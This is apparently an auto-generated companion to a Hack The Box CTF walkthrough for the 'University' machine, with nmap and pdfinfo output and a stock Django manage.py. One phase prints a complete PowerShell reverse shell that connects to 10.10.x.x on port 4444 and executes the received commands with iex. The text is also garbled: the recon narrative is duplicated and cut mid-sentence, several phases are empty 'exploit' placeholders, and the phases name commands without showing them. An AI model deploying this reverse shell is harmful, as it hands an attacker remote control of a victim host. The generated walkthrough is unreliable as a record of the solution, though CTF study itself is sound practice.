# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2BF07F857B959865`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Insane/University/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Insane/University/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon I would like check the index page of the default port 80 http://university.htb/accounts/login/SDC/ This page gives us a way to login with digital certificate. So I guess there would be a target of exploitation, because of upload link. By using burp to catch the packet, we found it just like a normal way to upload files and nothing interesting. So let's try to register a valid account to find deeper target. There are two choice of account for us 1,student account After login to this account, we would be attractive by request Signed-Cret For this request, I think if we can get the valid username of employee, then we can get their certificate easily. 2,professor account In this place, it needs the employee to confirm the request to create the account of professor.So I guess there would be XSS vulner. Firstly I would find the valid username for us.(Alright, this is a rabbit hole for

## Concept

1,Recon I would like check the index page of the default port 80 http://university.htb/accounts/login/SDC/ This page gives us a way to login with digital certificate. So I guess there would be a target of exploitation, because of upload link. By using burp to catch the packet, we found it just like a normal way to upload files and nothing interesting. So let's try to register a valid account to find deeper target. There are two choice of account for us 1,student account After login to this account, we would be attractive by request Signed-Cret For this request, I think if we can get the valid username of employee, then we can get their certificate easily. 2,professor account In this place, it needs the employee to confirm the request to create the account of professor.So I guess there would be XSS vulner. Firstly I would find the valid username for us.(Alright, this is a rabbit hole for

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

burpsuite, curl, python, file, pdfinfo

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          nginx 1.24.0
|_http-server-header: nginx/1.24.0
|_http-title: Did not follow redirect to http://university.htb/
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2024-10-30 10:16:06Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: university.htb0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2179/tcp  open  vmrdp?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: university.htb0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-titl

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
pdfinfo profile.pdf
Title:           University | wither Profile
Subject:
Keywords:
Author:
Creator:         (unspecified)
Producer:        xhtml2pdf 
CreationDate:    Tue Oct 29 15:58:11 2024 EDT
ModDate:         Tue Oct 29 15:58:11 2024 EDT
Custom Metadata: no
Metadata Stream: no
Tagged:          no
UserProperties:  no
Suspects:        no
Form:            none
JavaScript:      no
Pages:           1
Encrypted:       no
Page size:       595.276 x 841.89 pts (A4)
Page rot:        0
File size:       7554 bytes
Optimized:       no
PDF version:     1.4

xhtml2pdf
About
A library for converting HTML into PDFs using ReportLab
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** $client = New-Object System.Net.Sockets.TCPClient("10.10.x.x", 4444);
$stream = $client.GetStream();
[byte[]]$buffer = 0..65535|%{0};
while(($i = $stream.Read($buffer, 0, $buffer.Length)) -ne 0) {
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($buffer,0, $i);
    $sendback = (iex $data 2>&1 | Out-String );
    $sendback2  = $sendback + "PS " + (pwd).Path + "> ";
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
}
$client.Close()

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:

                exploit

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:

                exploit

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
manage.py

#!/usr/bin/env python
"""Django's command-line utility for administrative tasks."""
import os
import sys

def main():
    """Run administrative tasks."""
    os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'University.settings')
    try:
        from django.core.management import execute_from_command_line
    except ImportError as exc:
        raise ImportError(
            "Couldn't import Django. Are you sure it's installed and "
            "available on your PYTHONPATH environment variable? Did you "
            "forget to activate a virtual environment?"
        ) from exc
    execute_from_command_line(sys.argv)

if __name__ == '__main__':
    main()
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Insane/University/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Insane/University/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
